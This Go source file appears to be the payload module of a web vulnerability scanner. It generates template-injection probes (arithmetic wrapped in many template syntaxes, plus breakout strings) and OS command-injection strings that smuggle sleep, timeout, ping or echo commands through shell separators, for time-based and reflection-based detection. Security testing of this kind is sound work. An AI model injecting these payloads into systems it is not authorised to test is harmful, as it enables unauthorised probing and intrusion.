package payload

import (
	"crypto/rand"
	"encoding/hex"
	"strconv"
)

func Marker() string {
	buffer := make([]byte, 5)
	if _, err := rand.Read(buffer); err != nil {
		return "brc00000000"
	}
	return "brc" + hex.EncodeToString(buffer)
}

func number(minimum int) int {
	buffer := make([]byte, 2)
	if _, err := rand.Read(buffer); err != nil {
		return minimum + 123
	}
	value := int(buffer[0])<<8 | int(buffer[1])
	return minimum + value%minimum
}

type Arithmetic struct {
	Literal string
	Product string
}

func Compute() Arithmetic {
	left := number(997)
	right := number(443)
	return Arithmetic{
		Literal: strconv.Itoa(left) + "*" + strconv.Itoa(right),
		Product: strconv.Itoa(left * right),
	}
}

func Syntaxes() []string {
	return []string{
		"{{EXPR}}",
		"${EXPR}",
		"${{EXPR}}",
		"#{EXPR}",
		"<%= EXPR %>",
		"{EXPR}",
		"*{EXPR}",
		"@(EXPR)",
		"~{EXPR}",
		"#set($seed=EXPR)$seed",
	}
}

func Wrap(syntax, expression string) string {
	return replace(syntax, "EXPR", expression)
}

func Breakouts() []string {
	return []string{
		"}}",
		"%}",
		"\"}}",
		"'}}",
		"*/",
		"%>",
		"-->",
		"\"",
		"'",
		"${}",
		"}",
	}
}

func replace(template, token, value string) string {
	out := make([]byte, 0, len(template)+len(value))
	for index := 0; index < len(template); {
		if index+len(token) <= len(template) && template[index:index+len(token)] == token {
			out = append(out, value...)
			index += len(token)
			continue
		}
		out = append(out, template[index])
		index++
	}
	return string(out)
}

type Timed struct {
	Payload string
	System  string
}

func Times(seconds int) []Timed {
	delay := strconv.Itoa(seconds)
	sleep := "sleep " + delay
	timeout := "timeout /t " + delay
	ping := "ping -n " + delay + " 127.0.0.1"
	unix := []string{
		";" + sleep,
		"; " + sleep + " ;",
		"|" + sleep,
		"||" + sleep,
		"&&" + sleep,
		"\n" + sleep + "\n",
		"$(" + sleep + ")",
		"`" + sleep + "`",
		"';" + sleep + ";'",
		"\";" + sleep + ";\"",
	}
	windows := []string{
		"&" + timeout,
		"&&" + timeout,
		"|" + ping,
		"&" + ping + "&",
	}
	var out []Timed
	for _, payload := range unix {
		out = append(out, Timed{Payload: payload, System: "unix"})
	}
	for _, payload := range windows {
		out = append(out, Timed{Payload: payload, System: "windows"})
	}
	return out
}

func Echoes(marker string) []string {
	show := "echo " + marker
	space := "echo${IFS}" + marker
	return []string{
		";" + show,
		"|" + show,
		"&&" + show,
		"$(" + show + ")",
		"`" + show + "`",
		"';" + show + ";'",
		"\";" + show + ";\"",
		"\n" + show + "\n",
		";" + space,
		"&" + show,
	}
}
